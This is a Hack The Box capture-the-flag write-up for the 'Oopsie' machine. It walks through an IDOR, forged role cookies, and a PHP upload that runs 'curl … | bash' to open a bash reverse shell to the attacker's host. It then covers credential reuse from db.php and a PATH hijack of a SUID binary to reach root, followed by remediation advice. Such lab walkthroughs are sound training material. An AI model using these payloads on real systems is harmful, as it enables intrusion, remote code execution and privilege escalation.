# Oopsie — Hack The Box

| Field | Value |
|-------|-------|
| Platform | Hack The Box |
| Operating system | Linux (Ubuntu) |
| Difficulty | Very Easy |
| Category | Starting Point (Tier 2) |
| IP | 10.129.72.252 |
| Techniques | IDOR, cookie tampering, file upload → RCE, PATH hijacking on SUID binary |
| Writeup author | Samuel Sarmiento |

---

## Executive summary

The *MegaCorp Automotive* web application exposes a login panel accessible as a guest and a **Broken Access Control** flaw. Through an **IDOR** the system accounts are enumerated and the administrator's identifier is obtained; by forging the session **cookies**, the admin panel is reached, which allows **unvalidated file uploads**. This yields remote code execution and a reverse shell as `www-data`. Inside the host, plaintext credentials are found in `db.php`, granting SSH access as `robert`. Finally, a **SUID binary** (`bugtracker`) that invokes `cat` without an absolute path enables a **PATH hijack** and escalation to `root`.

**Attack chain:** `Recon → IDOR → Cookie forging → File upload RCE → www-data → db.php (robert) → PATH hijack SUID → root`

---

## 1. Reconnaissance

### 1.1 VPN connection

```bash
sudo openvpn Oopsie.ovpn
ip a            # verify the tun0 interface and connectivity
```

### 1.2 Port scan

```bash
sudo nmap -privileged -sV -sC -oN oopsie_scan.txt 10.129.72.252
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Welcome
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 7.6p1 |
| 80 | HTTP | Apache 2.4.29 |

### 1.3 Web enumeration

Port 80 serves the *MegaCorp Automotive* site. Intercepting traffic with **Burp Suite** + **FoxyProxy** reveals the login path `/cdn-cgi/login`.

![MegaCorp Automotive site](img/01-web-megacorp.png)

The login offers a **guest** option (`/cdn-cgi/login/?guest=true`) that validates the session without a password.

---

## 2. Exploitation — Initial access

### 2.1 Broken Access Control: IDOR (CWE-639)

**What it is:** an insecure direct object reference lets you access other users' data by changing a client-controlled identifier.

Once logged in as guest, the accounts panel uses an `id` parameter in the URL:

```
http://10.129.72.252/cdn-cgi/login/admin.php?content=accounts&id=2
```

`id=2` corresponds to the guest itself (Access ID `2233`).

![Guest account via IDOR](img/02-idor-guest.png)

Iterating the parameter enumerates other accounts. `id=1` returns the **administrator** account (Access ID `34322`):

![Admin account via IDOR](img/03-idor-admin.png)

| id | User | Access ID | Email |
|----|------|-----------|-------|
| 1 | admin | 34322 | admin@megacorp.com |
| 2 | guest | 2233 | guest@megacorp.com |
| 4 | john | 8832 | john@tafcz.co.uk |

### 2.2 Cookie forging

Access to the panel depends on the `role` and `user` cookies, not on a server-validated session. They are changed using the administrator's Access ID:

```
role=admin
user=34322
```

![Cookies tampered to admin](img/04-cookies-admin.png)

With those cookies, the admin panel — including the **Uploads** section — becomes reachable.

### 2.3 File upload → RCE (CWE-434)

The upload form validates neither the extension nor the file type, so a `.php` file can be uploaded. A harmless file is uploaded first to confirm that Apache executes the uploaded PHP and to learn where it lands (`/uploads/`):

![File uploaded successfully](img/05-upload-ok.png)

Confirmed, a `pandas.php` is uploaded that downloads and executes a script from our machine:

```php
<?php system('curl http://10.10.15.252:8000/img | bash'); ?>
```

The `img` file holds the reverse shell:

```bash
/bin/bash -i >& /dev/tcp/10.10.15.252/9001 0>&1
```

In parallel, the file server and the listener are started:

```bash
python3 -m http.server 8000      # serves the 'img' file
nc -lvnp 9001                    # catches the reverse shell
```

Visiting `http://10.129.72.252/uploads/pandas.php` returns a shell as `www-data`:

![Reverse shell as www-data](img/06-revshell-www-data.png)

> Note: `pandas.php` had to be re-sent after a first failed attempt where the server received no connection.

---

## 3. Post-exploitation / Lateral movement

Inside `/var/www/html/cdn-cgi/login/`, the file `db.php` holds plaintext database credentials:

![db.php with credentials (redacted)](img/09-dbphp-censored.png)

```php
<?php
$conn = mysqli_connect('localhost','robert','**********','garage');
?>
```

That password is reused to log in over SSH as `robert`:

```bash
ssh robert@10.129.72.252
```

**User flag** (`/home/robert/user.txt`): `***redacted***`

---

## 4. Privilege escalation — PATH hijacking (CWE-426)

Search for binaries owned by the `bugtracker` group:

```bash
find / -group bugtracker 2>/dev/null
# /usr/bin/bugtracker
```

![bugtracker binary](img/07-find-bugtracker.png)

`bugtracker` is a **SUID** binary (runs with root privileges) that internally calls `cat` **without an absolute path**. This enables a PATH hijack: we create a fake `cat` in a directory placed first in `PATH`.

```bash
cd /tmp
echo '/bin/sh' > cat
chmod +x cat
export PATH=/tmp:$PATH
/usr/bin/bugtracker
```

When prompted for the *Bug ID*, the binary runs our fake `cat` with root privileges, spawning a shell as `root`.

![PATH hijacking](img/08-path-hijack.png)

**Root flag** (`/root/root.txt`): `***redacted***`

---

## 5. Remediation

| Vulnerability | Severity | Recommendation |
|----------------|-----------|---------------|
| IDOR in `admin.php` | High | Enforce authorization server-side on every request; do not expose direct identifiers. |
| Trusted role cookies | Critical | Manage sessions server-side; sign/encrypt cookies and never derive privileges from client-tamperable values. |
| Unvalidated file upload | Critical | Validate extension and MIME, rename files, store outside the webroot and disable execution in `/uploads`. |
| Plaintext credentials in `db.php` | High | Use environment variables or a secrets manager; restrict file permissions. |
| SUID `bugtracker` with relative `cat` | Critical | Call binaries with absolute paths; review whether the SUID bit is needed. |

---

## 6. Lessons learned

- Access control based on client-side cookies is trivial to bypass; authorization must live on the server.
- PATH hijacking is a classic vector when a privileged binary calls commands without an absolute path (see [GTFOBins](https://gtfobins.github.io/)).

## References

- [GTFOBins](https://gtfobins.github.io/)
- [HackTricks — Linux Privilege Escalation](https://book.hacktricks.wiki/)
- [OWASP — Broken Access Control](https://owasp.org/Top10/A01_2021-Broken_Access_Control/)
